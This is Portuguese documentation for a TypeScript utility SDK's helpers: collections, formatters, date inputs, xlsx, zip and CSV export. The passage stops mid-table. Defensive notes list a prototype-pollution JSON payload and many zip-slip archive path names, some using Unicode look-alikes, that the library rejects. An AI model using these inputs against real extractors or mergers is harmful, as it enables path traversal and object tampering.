# Utilitários

Coleção de funções puras, sem dependência de React, pra resolver as tarefas chatas do dia a dia — agrupar listas, mesclar objetos, debouncar callbacks, formatar bytes. Tudo é importado direto de `tempest-react-sdk` e funciona em qualquer ambiente JS (browser, Node, worker).

```ts
import { groupBy, pick, debounce, formatBytes } from "tempest-react-sdk";
```

!!! tip "Tree-shaking"
    Cada função é um export nomeado independente. Importe só o que usar — o bundler do seu app remove o resto.

---

<!-- gallery:utils -->
[![Formatters na gallery](assets/gallery/utils.webp)](gallery.md)

*Seção `utils` da [gallery](gallery.md) — rode localmente para interagir.*
<!-- /gallery -->

## Arrays

Helpers de coleção que **nunca mutam** a entrada — sempre devolvem um novo array (ou objeto).

| Função                     | Assinatura                                                  | O que faz                                                        |
| -------------------------- | ----------------------------------------------------------- | ---------------------------------------------------------------- |
| `groupBy(items, key)`      | `<T, K>(items: T[], key: (item: T) => K) => Record<K, T[]>` | Agrupa items em baldes pela chave retornada por `key`.           |
| `uniqueBy(items, key)`     | `<T>(items: T[], key: (item: T) => unknown) => T[]`         | Remove duplicatas, mantendo a primeira ocorrência de cada chave. |
| `chunk(items, size)`       | `<T>(items: T[], size: number) => T[][]`                    | Quebra a lista em pedaços de no máximo `size` items.             |
| `range(start, end, step?)` | `(start: number, end: number, step?: number) => number[]`   | Gera uma faixa numérica `[start, end)` com passo `step` (1).     |

```ts
import { groupBy, uniqueBy, chunk, range } from "tempest-react-sdk";

groupBy([1, 2, 3, 4], (n) => (n % 2 === 0 ? "even" : "odd"));
// { odd: [1, 3], even: [2, 4] }

uniqueBy(
  [
    { id: 1, v: "a" },
    { id: 1, v: "b" },
    { id: 2, v: "c" },
  ],
  (u) => u.id,
);
// [{ id: 1, v: "a" }, { id: 2, v: "c" }]

chunk([1, 2, 3, 4, 5], 2); // [[1, 2], [3, 4], [5]]

range(0, 5); // [0, 1, 2, 3, 4]
range(0, 10, 2); // [0, 2, 4, 6, 8]
range(5, 0, -1); // [5, 4, 3, 2, 1]
```

!!! warning "`chunk` exige `size >= 1`"
    Chamar `chunk(items, 0)` lança `RangeError`. `range` com passo na direção errada (ou `0`) devolve `[]` em vez de estourar.

---

## Objetos

Cópias imutáveis e merge recursivo. Nenhuma dessas funções altera a entrada.

| Função                   | Assinatura                                                | O que faz                                                           |
| ------------------------ | --------------------------------------------------------- | ------------------------------------------------------------------- |
| `pick(obj, keys)`        | `<T, K extends keyof T>(obj: T, keys: K[]) => Pick<T, K>` | Novo objeto só com as chaves pedidas (chaves ausentes são puladas). |
| `omit(obj, keys)`        | `<T, K extends keyof T>(obj: T, keys: K[]) => Omit<T, K>` | Novo objeto sem as chaves indicadas.                                |
| `deepMerge(target, src)` | `<T>(target: T, source: DeepPartial<T>) => T`             | Merge recursivo de objetos planos; arrays/instâncias substituem.    |
| `isEmpty(value)`         | `(value: unknown) => boolean`                             | `true` pra `null`, `""`, `[]`, `{}`, `Map`/`Set` vazios.            |

```ts
import { pick, omit, deepMerge, isEmpty } from "tempest-react-sdk";

pick({ id: 1, name: "Ana", age: 30 }, ["id", "name"]);
// { id: 1, name: "Ana" }

omit({ id: 1, name: "Ana", age: 30 }, ["age"]);
// { id: 1, name: "Ana" }

interface Settings {
  a: number;
  nested: { x: number; y: number; z?: number };
}

const base: Settings = { a: 1, nested: { x: 1, y: 2 } };

deepMerge(base, { nested: { y: 20, z: 30 } });
// { a: 1, nested: { x: 1, y: 20, z: 30 } }

isEmpty(0); // false — números nunca são "vazios"
isEmpty(false); // false
isEmpty(""); // true
```

!!! info "`deepMerge` não funde arrays"
    Arrays e valores não-planos (datas, instâncias de classe, primitivos) **substituem** o valor do `target` inteiro — não há merge elemento a elemento. `deepMerge({ tags: ["a", "b"] }, { tags: ["c"] })` resulta em `{ tags: ["c"] }`.

---

!!! check "`deepMerge` ignora `__proto__`, `constructor` e `prototype`"
    Atribuir `result["__proto__"]` não cria chave: **troca o protótipo** do resultado. Um JSON de configuração com `{"__proto__": {"isAdmin": true}}` produzia um objeto cujo `isAdmin` lia `true` por herança enquanto `Object.keys` não mostrava nada. Nenhum protótipo global era tocado; as três chaves agora são puladas, em qualquer nível.

## Type guards

Narrowing seguro de tipos. Combinam bem com `Array.prototype.filter` e `switch` exaustivos.

| Função                         | Assinatura                                             | O que faz                                                |
| ------------------------------ | ------------------------------------------------------ | -------------------------------------------------------- |
| `isDefined(value)`             | `<T>(value: T \| null \| undefined) => value is T`     | `true` quando o valor não é `null` nem `undefined`.      |
| `isString(value)`              | `(value: unknown) => value is string`                  | `true` pra string primitiva.                             |
| `isNumber(value)`              | `(value: unknown) => value is number`                  | `true` pra número, **excluindo** `NaN`.                  |
| `isPlainObject(value)`         | `(value: unknown) => value is Record<string, unknown>` | `true` só pra objeto literal (não array/data/instância). |
| `assertNever(value, message?)` | `(value: never, message?: string) => never`            | Lança sempre — marca caminhos inalcançáveis.             |

```ts
import { isDefined, isNumber, assertNever } from "tempest-react-sdk";

const xs: (number | null)[] = [1, null, 2];
const clean: number[] = xs.filter(isDefined); // [1, 2] — tipo já narrowed

isNumber(NaN); // false
isNumber("42"); // false

type Shape = "circle" | "square";
function area(shape: Shape): number {
  switch (shape) {
    case "circle":
      return 1;
    case "square":
      return 2;
    default:
      return assertNever(shape); // erro de compilação se um caso for esquecido
  }
}
```

!!! tip "`assertNever` é checagem de exaustividade"
    Use no `default` de um `switch`. Se você adicionar um membro novo à union e esquecer de tratá-lo, o TypeScript reclama na hora da compilação — e o runtime falha alto se algo escapar.

---

## Funções

Wrappers de controle de execução. `debounce` e `throttle` expõem `.cancel()`.

| Função               | Assinatura                                                                     | O que faz                                                          |
| -------------------- | ------------------------------------------------------------------------------ | ------------------------------------------------------------------ |
| `debounce(fn, wait)` | `<A>(fn: (...a: A) => void, wait: number) => ((...a: A) => void) & { cancel }` | Adia `fn` até `wait` ms sem novas chamadas (trailing-edge).        |
| `throttle(fn, wait)` | `<A>(fn: (...a: A) => void, wait: number) => ((...a: A) => void) & { cancel }` | Executa no máximo 1x por `wait` ms (leading + trailing edge).      |
| `once(fn)`           | `<A, R>(fn: (...a: A) => R) => (...a: A) => R`                                 | Roda `fn` só na primeira chamada; depois devolve o cache.          |
| `memoizeOne(fn)`     | `<A, R>(fn: (...a: A) => R) => (...a: A) => R`                                 | Memoiza apenas a última chamada (args comparados com `Object.is`). |

```ts
import { debounce, throttle, once, memoizeOne } from "tempest-react-sdk";

const save = debounce((q: string) => search(q), 300);
save("a");
save("ab");
save("abc"); // só "abc" roda após 300ms
save.cancel(); // cancela a chamada pendente

const onScroll = throttle(() => render(), 200);
window.addEventListener("scroll", onScroll);

const init = once(() => expensiveSetup());
init(); // roda
init(); // devolve o mesmo resultado, sem re-rodar

const select = memoizeOne((a: number, b: number) => a + b);
select(1, 2); // calcula 3
select(1, 2); // cache 3
select(2, 2); // recalcula 4
```

!!! note "`memoizeOne` lembra só do último"
    Diferente de um cache LRU — qualquer lista de argumentos diferente recomputa e substitui o cache. Ideal pra selectors derivados de props.

---

## Promises

| Função                           | Assinatura                                                             | O que faz                                                      |
| -------------------------------- | ---------------------------------------------------------------------- | -------------------------------------------------------------- |
| `sleep(ms)`                      | `(ms: number) => Promise<void>`                                        | Resolve depois de `ms` milissegundos.                          |
| `withTimeout(promise, ms, msg?)` | `<T>(promise: Promise<T>, ms: number, message?: string) => Promise<T>` | Corre `promise` contra um timeout; rejeita com `TimeoutError`. |

```ts
import { sleep, withTimeout } from "tempest-react-sdk";

await sleep(500); // pausa meio segundo

try {
  await withTimeout(fetch("/slow"), 3000, "request too slow");
} catch (error) {
  // error.name === "TimeoutError" quando estourou os 3s
}
```

---

## IDs

| Função              | Assinatura                    | O que faz                                                         |
| ------------------- | ----------------------------- | ----------------------------------------------------------------- |
| `randomId(prefix?)` | `(prefix?: string) => string` | Id resistente a colisão (usa `crypto.randomUUID()` com fallback). |

```ts
import { randomId } from "tempest-react-sdk";

randomId(); // "9f1c2b3a-..." (uuid) ou "lq3f8k-4a9z1" (fallback)
randomId("user"); // "user-9f1c2b3a-..."
```

!!! tip "Bom pra keys de UI"
    Use em listas geradas no cliente quando não há id estável vindo do servidor. Para ids persistidos, prefira o id real do backend.

---

## Strings

| Função                            | Assinatura                                                     | O que faz                                                     |
| --------------------------------- | -------------------------------------------------------------- | ------------------------------------------------------------- |
| `capitalize(value)`               | `(value: string) => string`                                    | Maiúscula só no primeiro caractere.                           |
| `camelCase(value)`                | `(value: string) => string`                                    | Converte pra `camelCase`.                                     |
| `kebabCase(value)`                | `(value: string) => string`                                    | Converte pra `kebab-case` (quebra também em `camelCase`).     |
| `pluralize(count, singular, pl?)` | `(count: number, singular: string, plural?: string) => string` | Escolhe singular/plural pela contagem (devolve só a palavra). |

```ts
import { capitalize, camelCase, kebabCase, pluralize } from "tempest-react-sdk";

capitalize("hello world"); // "Hello world"

camelCase("foo-bar_baz"); // "fooBarBaz"
camelCase("API response"); // "apiResponse"

kebabCase("helloWorld"); // "hello-world"
kebabCase("APIResponse"); // "api-response"

pluralize(1, "item"); // "item"
pluralize(3, "item"); // "items"
pluralize(2, "person", "people"); // "people"
```

!!! note "Pré-existentes — `slugify` e `truncate`"
    Já presentes no módulo de strings: `slugify(input)` gera um slug URL-safe (`"São Paulo / Centro"` → `"sao-paulo-centro"`), e `truncate(input, max, suffix?)` corta texto em `max` caracteres acrescentando `…` (ou o `suffix` informado).

---

## Números

| Função                             | Assinatura                                     | O que faz                                                  |
| ---------------------------------- | ---------------------------------------------- | ---------------------------------------------------------- |
| `formatBytes(bytes, decimals?)`    | `(bytes: number, decimals?: number) => string` | Tamanho legível em B/KB/MB/GB/TB (base 1024).              |
| `formatCompactNumber(value, loc?)` | `(value: number, locale?: string) => string`   | Notação compacta (`1.2K`, `3.4M`) via `Intl.NumberFormat`. |
| `percentOf(part, total)`           | `(part: number, total: number) => number`      | Percentual 0–100, com base zero devolvendo `0`.            |
| `formatPercent(value, options?)`   | `(value: number, options?: { decimals?: number; mode?: "round" \| "truncate"; locale?: string }) => string` | Fração 0–1 como percentual; `decimals` default `1`, `mode` default `"round"`, `locale` default `"pt-BR"`.  |

```ts
import { formatBytes, formatCompactNumber, clamp } from "tempest-react-sdk";

formatBytes(0); // "0 B"
formatBytes(1536); // "1.5 KB"
formatBytes(1536, 2); // "1.50 KB"

formatCompactNumber(1234); // "1.2K"
formatCompactNumber(5600000); // "5.6M"
formatCompactNumber(1234, "pt-BR"); // "1,2 mil"

formatPercent(0.9874); // "98,7%"
formatPercent(0.9874, { decimals: 2 }); // "98,74%"
formatPercent(0.125, { locale: "en" }); // "12.5%"
formatPercent(0 / 0); // "—"
```

!!! tip "`decimals` é fixo: preenche e trunca"
    `formatPercent(0.5, { decimals: 3 })` é `"50,000%"`, não `"50%"`. Coluna de
    números fica alinhada, que é o caso em que a casa a mais importa — a confiança
    de um classificador a 98,7% no card de resumo e a 98,74% na tela de detalhe são
    duas leituras diferentes do mesmo número, e a precisão pertence ao call site.

!!! danger "Entrada não-finita vira `—`, não `NaN%`"
    `Intl.NumberFormat` renderiza `NaN` como `"NaN%"` e `Infinity` como `"∞%"` —
    uma divisão por zero lá em cima vira uma tela que parece bug em vez de dado
    ausente. `formatPercent` devolve `"—"`, alinhado com o `formatDurationMs` de
    `/perf`, que já respondia assim.

    O par com `percentOf` continua valendo: ele recebe **fração** (0–1), então é
    `formatPercent(percentOf(a, b) / 100)`.

!!! note "Pré-existente — `clamp`"
    `clamp(value, min, max)` prende um número no intervalo `[min, max]` (e tolera `min > max`, trocando os limites). `clamp(120, 0, 100)` → `100`.

!!! danger "`percentOf` existe pelo `NaN%`, não pela divisão"
    `(ativos / total) * 100` com `total === 0` produz `NaN`, e `NaN%` no painel vazio é a forma mais comum de um dashboard anunciar que ainda não tem dado. `percentOf(5, 0)` é `0`; não-finito também vira `0`.
    Ele **não** limita em 100 — 150% de uma meta é dado real que alguém quer ver.
    Cuidado com o par: `formatPercent` recebe **fração** (0–1), então é `formatPercent(percentOf(a, b) / 100)`.

### Truncar em vez de arredondar — `mode: "truncate"`

Confiança de modelo é o caso em que arredondar mente: 99,996% com duas casas vira `"100,00%"`, e o usuário lê certeza que o modelo nunca afirmou. `mode: "truncate"` corta as casas excedentes em direção ao zero:

```ts
import { formatPercent } from "tempest-react-sdk";

formatPercent(0.99996, { decimals: 2 }); // "100,00%"
formatPercent(0.99996, { decimals: 2, mode: "truncate" }); // "99,99%"
formatPercent(0.57, { decimals: 2, mode: "truncate" }); // "57,00%"
formatPercent(-0.12345, { decimals: 2, mode: "truncate" }); // "-12,34%"
```

!!! danger "`Math.trunc(valor * 10000)` erra 573 de 10001 frações"
    A multiplicação arredonda **antes** do corte: `0.57 * 10000` é `5699.999999999999`, então a versão ingênua mostra `"56,99%"` para 57%. Medido sobre toda fração `i / 10000` de 0 a 1, ela erra 573 dos 10001 valores com duas casas, e 3 de 101 com zero casas (`0.29 * 100` é `28.999999999999996`). O SDK desloca o expoente decimal da representação textual do número (`"0.57e4"`), que vira o inteiro exato: zero erros nas mesmas grades — fixado em `src/utils/format-percent-truncate.test.ts`.

### Moeda a partir de centavos — `formatCents` {#format-cents}

Dinheiro que anda em centavos inteiros (o que o `<MoneyInput>`, o `<Money>` e todo gateway de
pagamento entregam) se formata direto dos centavos, sem dividir por 100 antes:

```ts
import { formatCents } from "tempest-react-sdk";

formatCents(1234); // "R$ 12,34"
formatCents(null); // "—"
formatCents(null, { fallback: "" }); // "" — para alimentar um <input>
formatCents(500, { currency: "USD", locale: "en-US" }); // "$5.00"
```

É o irmão em centavos do `formatCurrency`, que recebe reais e é fixo em BRL. Centavo fracionário
é arredondado para o mais próximo.

!!! info "Por que não `formatCurrency(cents / 100)`"
    A divisão é um float, e no topo da faixa de inteiros seguros ela perde o último centavo:
    `formatCurrency(9007199254740991 / 100)` dá `R$ 90.071.992.547.409,90`; os dígitos dizem
    `,91`. O `formatCents` monta a string decimal a partir dos dígitos (`"90071992547409.91"`) e
    entrega ao `Intl.NumberFormat`, que formata string decimal de forma exata.

---

## Rótulo de dia — `relativeDayLabel`

Lista agrupada por dia (mensagens, histórico, extrato) precisa de cabeçalho "Hoje", "Ontem" ou a data. `relativeTime` responde outra pergunta — quanto tempo passou ("2 horas atrás") —, então os dois discordam perto da meia-noite, de propósito: às 00:10, uma mensagem das 23:50 é "20 min atrás" **e** "Ontem".

```ts
import { relativeDayLabel } from "tempest-react-sdk";

const now = new Date(2026, 4, 16, 10, 0);

relativeDayLabel(new Date(2026, 4, 16, 8, 0), { now }); // "Hoje"
relativeDayLabel("2026-05-15", { now }); // "Ontem"
relativeDayLabel("2026-05-10", { now }); // "10/05/2026"
relativeDayLabel(new Date(2026, 4, 15), { now, locale: "en" }); // "Yesterday"
relativeDayLabel(new Date(2026, 4, 16), { now, labels: { today: "Hoje cedo" } }); // "Hoje cedo"
relativeDayLabel(null); // "—"
```

| Opção      | Tipo                                     | Padrão                         |
| ---------- | ---------------------------------------- | ------------------------------ |
| `locale`   | `"pt-BR" \| "en"`                        | `"pt-BR"`, o mesmo de `relativeTime` |
| `now`      | `Date \| number`                         | `Date.now()`                   |
| `labels`   | `{ today?: string; yesterday?: string }` | `"Hoje"` / `"Ontem"` (ou `"Today"` / `"Yesterday"`) |
| `fallback` | `string`                                 | `"—"`                          |

!!! info "Dia do calendário local, não 24 horas"
    "Ontem" é a data local anterior à de hoje, comparada por ano/mês/dia no fuso do usuário — nunca `agora - 24h`. Num dia de horário de verão, que dura 23 ou 25 horas, subtrair 24 horas cai no dia errado. E `"2026-05-16"` sem hora é lido como data **local**: `new Date("2026-05-16")` é meia-noite UTC, que em UTC-3 é dia 15 às 21:00 — a data que o backend mandou viraria "Ontem".

Qualquer outro dia — amanhã, anteontem, ano passado — vira a data formatada no `locale`. Ausente responde o `fallback` e valor que não dá para interpretar responde `""`, como o `formatDate`.

---

## Valor ausente — uma resposta só

Todo campo de data de uma API é anulável (`deleted_at`, `expires_at`, metade dos `updated_at`), e todo número pode faltar. Os formatadores do SDK respondem a isso de um jeito só: **`—`**.

```ts
import { formatCurrency, formatDate, ABSENT_TEXT } from "tempest-react-sdk";

formatCurrency(saldo); // "—" quando saldo é null
formatDate(pedido.entregueEm); // "—" quando ainda não foi entregue
formatDate(pedido.entregueEm, { fallback: "pendente" }); // o texto é seu

ABSENT_TEXT; // "—", para quando a sua própria célula precisa combinar
```

Vale para `formatCurrency`, `formatBytes`, `formatCompactNumber`, `formatPercent`, `formatDate`, `formatDateTime` e `formatTime`. Os dois que alimentam `<input>` — `formatDateForInput` e `formatDateTimeForInput` — respondem **`""`**, porque é o que um input lê como "sem valor"; um travessão chegaria como conteúdo que o usuário precisa apagar antes de digitar.

!!! danger "Antes da 0.66.0, ausente virava número plausível"
    Medido na 0.65.0, com o que chegava à tela para uma coluna que o backend deixou nula:

    | entrada | `formatCurrency` | `formatBytes` | `formatCompactNumber` | `formatDate` |
    | --- | --- | --- | --- | --- |
    | `null` | `"R$ 0,00"` | `"NaN undefined"` | `"0"` | lança `TypeError` |
    | `undefined` | `"R$ NaN"` | `"NaN undefined"` | `"NaN"` | lança `TypeError` |

    Os dois zeros são o motivo de isto ser correção de dado, e não de aparência: `NaN` pelo menos **parece** quebrado, enquanto `R$ 0,00` e `0` são números que o leitor não tem como questionar — `Intl` converte `null` em zero, e ninguém a jusante distingue isso de um zero real.

    E `formatDate(null)` **derrubava a tela**: `null.getTime` é `TypeError`, então uma coluna anulável não rendia um espaço em branco, rendia um erro.

!!! tip "Ausente e inválido não são a mesma coisa"
    Valor presente que não dá para interpretar — um ISO corrompido — continua respondendo **`""`**, e isso é de propósito. Lendo um log, "ninguém preencheu" e "o que preencheram está quebrado" são achados diferentes, e o segundo é o que vale investigar. Uma célula vazia e uma com `—` param de significar a mesma coisa.

---

## Data sem hora e hora do dia — `formatDate`, `formatDateTime`, `formatTime` {#data-sem-hora}

O backend manda três formas diferentes, e cada formatador lê as três pelo que elas são:

```ts
import { formatDate, formatDateTime, formatTime } from "tempest-react-sdk";

formatDate("2026-11-16"); // "16/11/2026" — coluna `date`, em qualquer fuso
formatDateTime("2026-11-16T20:30:00Z"); // "16/11/2026, 17:30" em America/Sao_Paulo
formatTime("2026-11-16T20:30:00Z"); // "17:30" em America/Sao_Paulo
formatTime("08:05:00"); // "08:05" — coluna `time`, sem conversão de fuso
formatTime("2026-11-16"); // "" — data sem hora não tem hora para mostrar
```

- **Data sem hora** (`yyyy-MM-dd`) é um dia do calendário, não um instante: sai como o dia que ela nomeia, em qualquer fuso. Um dia que o mês não tem (`"2026-02-30"`) responde `""`.
- **Instante** (`Date`, ou string com data **e** hora) é convertido para o fuso de quem está vendo.
- **Hora do dia** (`HH:mm`, `HH:mm:ss`) só existe no `formatTime`, e sai como veio.

!!! danger "Até a 0.92.0, toda coluna `date` aparecia um dia antes no Brasil"
    `new Date("2026-11-16")` é meia-noite **UTC**, que em UTC-3 é dia 15 às 21:00. Medido com `TZ=America/Sao_Paulo node -e 'console.log(new Intl.DateTimeFormat("pt-BR").format(new Date("2026-11-16")))'`: `15/11/2026`. O `formatDate` mostrava `15/11/2026`, o `formatDateTime` mostrava `15/11/2026, 21:00`, e o `formatDate` do `createI18n`/`useI18n` errava igual. Agora a data sem hora é formatada em UTC — o mesmo dia em todo fuso —, e um `timeZone` passado ao `formatDate` do i18n não a move.

---

## Data para `<input type="date">` — `formatDateForInput`

`formatDate` produz `dd/MM/yyyy`, que um `<input type="date">` rejeita — ele exige `yyyy-MM-dd`. Todo formulário com data reescreve esse recorte, e reescreve errado.

```ts
import { formatDateForInput } from "tempest-react-sdk";

formatDateForInput(new Date(2026, 4, 16)); // "2026-05-16"
formatDateForInput("2026-05-16"); // "2026-05-16"
formatDateForInput("não é data"); // "" — o input lê como "sem valor"
```

!!! danger "`toISOString().slice(0, 10)` erra o dia, e erra só à noite"
    É o reflexo de todo mundo, e `toISOString` converte pra UTC antes: em UTC-3, qualquer horário depois das 21h reporta o **dia seguinte**. O formulário abre na data errada só pra quem mexe à noite, que é o pior tipo de bug pra reproduzir. `formatDateForInput` monta a data pelas partes **locais**.

!!! warning "String `yyyy-MM-dd` volta intacta — e isso é essencial, não atalho"
    `new Date("2026-05-16")` é meia-noite **UTC**, que em UTC-3 é dia 15 às 21h. Sem esse desvio, devolver ao input exatamente o valor que o backend mandou o moveria um dia pra trás.

---

## Data e hora para `<input type="datetime-local">` — `formatDateTimeForInput`

O irmão do anterior, para o campo que guarda **quando**, não só **qual dia**. A armadilha é idêntica — e aqui ela cobra a hora junto com a data.

```ts
import { formatDateTimeForInput } from "tempest-react-sdk";

formatDateTimeForInput(new Date(2026, 4, 16, 14, 30)); // "2026-05-16T14:30"
formatDateTimeForInput("2026-05-16T14:30"); // "2026-05-16T14:30"
formatDateTimeForInput("2026-05-16T14:30:45"); // "2026-05-16T14:30" — segundos caem
formatDateTimeForInput("não é data"); // "" — o input lê como "sem valor"
```

Um agendamento que volta do backend em ISO com fuso preenche o campo sem deslocar:

```tsx
import { formatDateTimeForInput } from "tempest-react-sdk";

interface Appointment {
    id: string;
    /** ISO 8601 com fuso, como o backend serializa. */
    startsAt: string;
}

export function AppointmentForm({ appointment }: { appointment: Appointment }) {
    return (
        <form method="post">
            <label htmlFor="startsAt">Início</label>
            <input
                id="startsAt"
                name="startsAt"
                type="datetime-local"
                defaultValue={formatDateTimeForInput(appointment.startsAt)}
            />
            <button type="submit">Salvar</button>
        </form>
    );
}
```

!!! danger "`toISOString().slice(0, 16)` erra a data **e** a hora"
    Mesma causa do irmão, dano maior: um horário das 22h em UTC-3 vira `2026-05-17T01:00` — o formulário abre no dia seguinte, de madrugada. `formatDateTimeForInput` monta tudo pelas partes **locais**.

!!! warning "String **com fuso** não volta intacta, e é de propósito"
    `"2026-05-16T14:30"` (ingênua) volta como está. `"2026-05-16T14:30:00Z"` **não** — é um instante diferente do que parece, então é convertido para o calendário local que o campo precisa mostrar. Só o formato exato `yyyy-MM-ddTHH:mm` pega o atalho.

!!! tip "Os segundos caem, e isso mantém o valor honesto"
    Um `datetime-local` anda de minuto em minuto a menos que o app defina `step`. Um `:ss` que o campo não representa seria descartado na primeira edição de qualquer jeito — truncar aqui faz o valor exibido e o valor submetido serem o mesmo.

---

## Planilhas `.xlsx` — `writeXlsx`

Exportar dados como CSV parece simples até um acento virar `Ã©` no Excel. `writeXlsx(headers, rows)` gera um workbook Office Open XML (`.xlsx`) de uma aba direto em memória — UTF-8 de ponta a ponta, então acentos sobrevivem em Excel/LibreOffice/Google Sheets sem a fragilidade de BOM do CSV. A única dependência é o `fflate` (usado para deflate do pacote), já embutido no SDK.

```ts
import { writeXlsx } from "tempest-react-sdk";

const bytes = writeXlsx(
  ["Nome", "Score", "Observação"],
  [
    ["Ada", 99, "aprovada"],
    ["Alan", 87, null], // null vira célula vazia
  ],
);

const blob = new Blob([bytes], {
  type: "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
});
```

- `headers: string[]` — a primeira linha (cabeçalho).
- `rows: (string | number | null)[][]` — cada valor vira uma célula: `number` usa o tipo nativo `"n"` (o app de planilha reconhece como número), `null` (ou `""`) vira célula vazia, o resto é string inline.
- Retorna os bytes do arquivo como `Uint8Array`.

O XML é enxuto de propósito: strings inline (sem tabela de shared-strings), sem estilos, sem merge. É um escritor **genérico** — mapeie seus registros de domínio para `headers`/`rows` na camada da sua aplicação.

!!! tip "Do byte ao usuário"
    Combine com [`shareOrDownloadBlob`](./share.md#exportar-um-arquivo-shareordownloadblob): `writeXlsx` → `new Blob([...])` → `shareOrDownloadBlob(blob, "dados.xlsx")` abre a sheet nativa no celular e baixa no desktop.

---

## Arquivos `.zip` — `createZip`

Exportar "a planilha **e** as fotos" é o caso comum, e um `.zip` de alguns MB montado de uma vez congela a tela. `createZip(entries, options)` monta o arquivo em fatias de ~8 ms, devolvendo o controle ao navegador entre elas — a barra de progresso anda e a rolagem não trava. É o par do `writeXlsx`, sobre o mesmo `fflate`.

```ts
import { createZip, shareOrDownloadBlob, writeXlsx } from "tempest-react-sdk";

export async function exportarHistorico(
  fotos: File[],
  onPercent: (percent: number) => void,
): Promise<void> {
  const planilha = writeXlsx(["Animal", "Grau FAMACHA"], [["Ovelha 12", 3]]);

  const zip = await createZip(
    [
      { path: "historico.xlsx", data: planilha },
      { path: "leia-me.txt", data: "Exportado pelo app — fotos em /fotos" },
      ...fotos.map((foto) => ({ path: `fotos/${foto.name}`, data: foto })),
    ],
    { onProgress: ({ loaded, total }) => onPercent(Math.round((loaded / total) * 100)) },
  );

  await shareOrDownloadBlob(zip, "historico.zip");
}
```

Pedaço por pedaço:

- **`entries`** — `{ path, data, level? }` na ordem do arquivo. `data` aceita `Blob` (um `File` do `<input>`), `Uint8Array` ou `string` (gravada em UTF-8). `path` usa `/` e precisa ser único: caminho vazio ou repetido lança `TypeError` antes de ler qualquer byte. O mesmo vale para o nome que deixaria um extrator ingênuo escrever fora da pasta de destino (*zip-slip*): segmento `..`, caminho absoluto (`/x`), letra de drive (`C:/x`, `C:x`), barra invertida ou NUL. O mesmo formato escrito com sósia Unicode também é recusado (#657): `．．/x` (ponto de largura total), `..∕x` (barra de divisão), `‥/x`, `..¥x` — um extrator que aplica NFKC, ou que converte o nome para a página de código ANSI do Windows com *best-fit*, devolve o caractere ASCII e o nome escapa da pasta. Sósia que não forma escape (`recibo ¥1000.pdf`, `a．b.jpg`) passa como está. Segmento feito só de pontos e espaços (`...`, `.. `, ` `) também é recusado (#684): o Win32 apara ponto e espaço no fim do segmento, e se `.. ` volta a ser `..` depende do extrator — nenhum arquivo de verdade tem esse nome. O `.` sozinho (`./leia-me.txt`) segue valendo. Duas dobras vão além de uma tabela (#885): qualquer caractere não-ASCII antes de `:` conta como letra de drive (`Ĉ:evil.exe`, `Ā:/x.txt` — as tabelas *best-fit* do Windows levam 344 caracteres a uma letra ASCII, e o Windows não cria nome com `:` de qualquer forma), e marca combinante é descartada antes da checagem, como faz uma conversão com `WC_DISCARDNS` (`..\u0301/x` é segmento `..`; `..\u0301x` também cai, porque a OEM 860 escreve o acento agudo combinante como `/`). A tabela de sósias sai de `node scripts/gen-zip-best-fit.mjs`, que lê as 15 tabelas que a Unicode publica em `WindowsBestFit` e as 17 páginas OEM do Windows (`C_<cp>.NLS`, #901): por elas `ŠŠsrvŠx` (OEM 860: `\\srv\x`), `..ˊx` (`../x`) e `C…x` (OEM 866: `C:x`) também são recusados. Por isso um nome que **começa** com `Š` na raiz (`Škoda.pdf`) é recusado — dentro de uma pasta (`fotos/Škoda.pdf`) passa. O `createZip` recusa em vez de reescrever o nome — só você sabe qual era o caminho pretendido. Subpasta com `/` (`fotos/a.jpg`) segue valendo.
- **`onProgress({ loaded, total })`** — em bytes de **entrada**. O `total` é conhecido antes de começar (tamanho do `Blob`, bytes UTF-8 da string), então a porcentagem é real desde a primeira chamada; a última sempre traz `loaded === total`.
- **`level`** — deflate de `0` (só guarda) a `9`. Padrão `6`.
- **`signal`** — um `AbortSignal` cancela no meio; a promise rejeita com o `reason` do sinal.
- Retorna um `Blob` `application/zip`, pronto para o `shareOrDownloadBlob`.

!!! tip "Foto não se comprime de novo"
    JPEG, PNG, WebP, MP4, ZIP, XLSX e companhia já são comprimidos. `createZip` os **guarda** (nível `0`) pela extensão: deflatá-los gasta CPU e não economiza nada. Medido com 4 MB de CSV + 20 × 200 KB de bytes aleatórios: 178–275 ms deflatando tudo, 48–70 ms guardando as "fotos", e o arquivo saiu do mesmo tamanho (4,11 MB contra 4,12 MB). Um `level` na entrada vence essa regra.

??? info "Detalhes técnicos: por que fatias e não Web Worker"
    O `zip()` assíncrono do `fflate` sobe **um worker por arquivo** e copia cada arquivo para ele. Medido no Node 24 com o `fflate` 0.8.3, sobre os mesmos 8,4 MB, em cinco rodadas:

    | variante | total | maior travada |
    | --- | --- | --- |
    | `zipSync` | 131–232 ms | 131–232 ms |
    | `zip()` (worker por arquivo) | 576–962 ms | 32–145 ms |
    | `createZip`, tudo deflatado | 178–275 ms | 12–30 ms |
    | `createZip`, fotos guardadas | 48–70 ms | 11–14 ms |

    O worker é cerca de três vezes mais lento, trava mais e só reporta progresso quando um arquivo inteiro termina. O `createZip` usa o `Zip` em streaming do `fflate`, alimentado em blocos de 64 KB, e cede a vez por `MessageChannel` (sem o piso de 4 ms do `setTimeout` aninhado). Os `Blob`s são lidos um por vez, na vez de cada um.

    Reproduza com `npm run build && node scripts/bench-zip.mjs 5` (máquina compartilhada, *load average* 13–19 durante a medição — os intervalos são largos por isso).

!!! note "Custo de bundle"
    `createZip` mora na raiz junto do `writeXlsx` — sem subpath, porque o `preserveModules` já separa: o `{ cn }` sozinho continua em 203 B. Quem importa `{ createZip }` paga 5,62 kB br **com** o `fflate` contado; `{ createZip, writeXlsx }` juntos, 6,71 kB (`npx size-limit`, medido depois da validação de nomes do #645).

---

## CSV — `toCsv` e `downloadCsv`

O `.xlsx` é o formato certo pra quem vai **abrir** a planilha. CSV é o formato certo pra quem vai **importar** o arquivo em outro sistema — e é o que quase todo painel acaba escrevendo na mão, errando sempre nos mesmos dois pontos: um nome com vírgula parte a linha, e um nome com aspas quebra justamente a proteção que as aspas deveriam dar.

```ts
import { toCsv, downloadCsv, type CsvColumn } from "tempest-react-sdk";

const COLUNAS: CsvColumn<Usuario>[] = [
  { key: "nome", header: "Nome" },
  { key: "email", header: "E-mail" },
  { key: "plano", header: "Plano", csv: (u) => u.plano?.label ?? "" },
];

const texto = toCsv(usuarios, COLUNAS); // string pronta
await downloadCsv(usuarios, COLUNAS, "usuarios.csv"); // entrega ao usuário
```

| Assinatura | O que faz |
| --- | --- |
